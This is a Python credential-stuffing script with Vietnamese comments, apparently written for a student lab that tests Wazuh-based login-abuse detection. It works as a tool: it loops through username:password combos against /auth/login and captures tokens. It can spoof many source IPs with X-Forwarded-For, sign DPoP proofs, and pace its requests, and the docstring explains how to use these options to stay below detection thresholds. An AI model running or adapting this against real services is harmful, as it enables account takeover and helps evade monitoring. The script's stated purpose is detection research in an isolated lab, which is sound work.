#!/usr/bin/env python3
"""KB1 — Credential Stuffing (chạy trên Kali, docs/scenarios.md).

Đọc file combo username:password (kb1_combos.txt) rồi bắn POST /auth/login liên tục.
500 combo gồm ~490 username ngẫu nhiên + 5 user yếu thật (trang, vy, bao, tuan, yen)
với mật khẩu yếu + ~5 user tên Việt với mật khẩu sai (hậu tố "wrong").

Before (BEHAVIOR_MODULE=off): API trả 401 nhưng không ghi stuffing_suspect → Wazuh không biết.
After  (BEHAVIOR_MODULE=on):  behavior.py đếm distinct username/IP, vượt ngưỡng → ghi
                               stuffing_suspect → Wazuh rule cảnh báo.

Chỉ dùng trong lab (mạng cô lập, tài khoản tự tạo).

    python3 kb1_stuffing.py --target https://192.168.50.30 --insecure
    python3 kb1_stuffing.py --target https://192.168.50.30 --insecure --delay 0 --combo kb1_combos.txt

Biến thể phân tán (docs/scenarios.md KB1): --xff-ips N giả N địa chỉ nguồn bằng header X-Forwarded-For,
xoay vòng theo từng request. Chỉ có tác dụng khi server TRUST_ANY_XFF=on (Before); After Nginx bỏ header này
nên mọi request vẫn tính về IP thật của Kali.
    python3 kb1_stuffing.py --target https://192.168.50.30 --insecure --xff-ips 20      # ~25 tài khoản/IP
Tự demo cách lách tầng phát hiện (điểm 6 tuần 4): đủ nhiều IP để mỗi IP dưới ngưỡng distinct username, và đủ
chậm để tổng toàn hệ thống dưới ngưỡng login_fail_global:
    python3 kb1_stuffing.py --target https://192.168.50.30 --insecure --xff-ips 125 --delay 1.3

Server DPOP=on: thêm --dpop (kẻ tấn công tự sinh khóa và ký proof cho mỗi lần login). Thiếu --dpop thì mọi
login bị 401 ở bước kiểm proof, TRƯỚC bước kiểm mật khẩu — không phải vì DPoP chặn được stuffing, mà vì script
chưa nói đúng giao thức; khi đó module hành vi cũng không đếm gì.
"""

import argparse
import json
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

# Màu terminal (Kali hỗ trợ)
RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RESET = "\033[0m"


def load_dpop_key():
    """--dpop: kẻ tấn công TỰ SINH một khóa DPoP (EC P-256) và ký proof bằng khóa đó (common/dpop.py ở gốc repo).

    DPoP gắn token với khóa của client, không ngăn ai tự tạo khóa cho phiên của chính mình — nên nó không phải
    control của kịch bản này. Cần PyJWT + cryptography (pip install pyjwt cryptography)."""
    repo_root = Path(__file__).resolve().parent.parent
    if str(repo_root) not in sys.path:
        sys.path.insert(0, str(repo_root))
    try:
        from common.dpop import DPoPKey
    except ImportError as exc:
        print(f"{RED}--dpop cần PyJWT + cryptography (common/dpop.py): pip install pyjwt cryptography ({exc}){RESET}")
        sys.exit(1)
    return DPoPKey.generate()


def auth_headers(key, method: str, url: str, token: str | None = None) -> dict[str, str]:
    """Header xác thực: Bearer khi không có khóa; có khóa thì scheme DPoP + proof (kèm ath nếu có token)."""
    headers = {}
    if token is not None:
        headers["Authorization"] = f"{'DPoP' if key is not None else 'Bearer'} {token}"
    if key is not None:
        headers["DPoP"] = key.make_proof(method, url, access_token=token)
    return headers


def attack(target: str, combo_file: str, delay: float, insecure: bool, xff_ips: int = 0, dpop: bool = False) -> None:
    ctx = ssl._create_unverified_context() if insecure else None
    key = load_dpop_key() if dpop else None

    with open(combo_file) as f:
        combos = [line.strip().split(":", 1) for line in f if ":" in line.strip()]

    total = len(combos)
    print(f"{CYAN}[*] KB1 Credential Stuffing{RESET}")
    print(f"    Target : {target}/auth/login")
    print(f"    Combos : {total} (từ {combo_file})")
    print(f"    Delay  : {delay}s giữa mỗi request")
    if xff_ips:
        print(f"    XFF    : giả {xff_ips} IP nguồn (10.66.x.y), ~{total / xff_ips:.0f} tài khoản/IP")
    print(f"{'─' * 60}")

    success = 0
    fail_401 = 0
    errors = 0
    start = time.time()

    for i, (username, password) in enumerate(combos, 1):
        body = json.dumps({"username": username, "password": password}).encode()
        headers = {"Content-Type": "application/json", **auth_headers(key, "POST", f"{target}/auth/login")}
        if xff_ips:
            n = (i - 1) % xff_ips
            headers["X-Forwarded-For"] = f"10.66.{n // 250}.{n % 250 + 1}"
        req = urllib.request.Request(f"{target}/auth/login", data=body, headers=headers)
        try:
            with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
                success += 1
                data = json.loads(resp.read())
                token_preview = data["access_token"][:20] + "…"
                print(f"  {GREEN}[{i}/{total}] {username} → 200 LOGIN THÀNH CÔNG ✓ token={token_preview}{RESET}")
        except urllib.error.HTTPError as exc:
            fail_401 += 1
            # In mỗi 50 dòng hoặc khi status khác 401
            if exc.code != 401:
                print(f"  {RED}[{i}/{total}] {username} → {exc.code}{RESET}")
            elif i <= 10 or i % 50 == 0 or i == total:
                print(f"  {YELLOW}[{i}/{total}] {username} → 401 (sai mật khẩu/không tồn tại){RESET}")
        except OSError as exc:
            errors += 1
            print(f"  {RED}[{i}/{total}] {username} → LỖI: {exc}{RESET}")

        if delay > 0:
            time.sleep(delay)

    elapsed = time.time() - start
    rps = total / elapsed if elapsed > 0 else 0
    print(f"{'─' * 60}")
    print(f"{CYAN}[*] Hoàn tất trong {elapsed:.1f}s ({rps:.1f} req/s){RESET}")
    print(f"    {GREEN}Thành công : {success}{RESET}")
    print(f"    {YELLOW}Thất bại   : {fail_401}{RESET}")
    if errors:
        print(f"    {RED}Lỗi mạng   : {errors}{RESET}")
    print()
    if success > 0:
        print(f"  {GREEN}→ {success} tài khoản bị chiếm! Kẻ tấn công lấy được access token.{RESET}")
    print(f"  → Kiểm tra Wazuh: log_type=behavior, event_type=stuffing_suspect")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB1 credential stuffing (lab đồ án).")
    parser.add_argument("--target", default="https://192.168.50.30", help="URL gốc của Web Server")
    parser.add_argument("--combo", default="kb1_combos.txt", help="file username:password")
    parser.add_argument("--delay", type=float, default=0.05, help="delay giữa các request (giây, mặc định 0.05)")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua cert tự ký")
    parser.add_argument("--xff-ips", type=int, default=0, help="giả N IP nguồn qua X-Forwarded-For (mặc định 0 = không giả)")
    parser.add_argument("--dpop", action="store_true", help="server DPOP=on: tự sinh khóa và ký proof cho mỗi login")
    args = parser.parse_args(argv)

    target = args.target.rstrip("/")
    attack(target, args.combo, args.delay, args.insecure, args.xff_ips, args.dpop)
    return 0


if __name__ == "__main__":
    sys.exit(main())
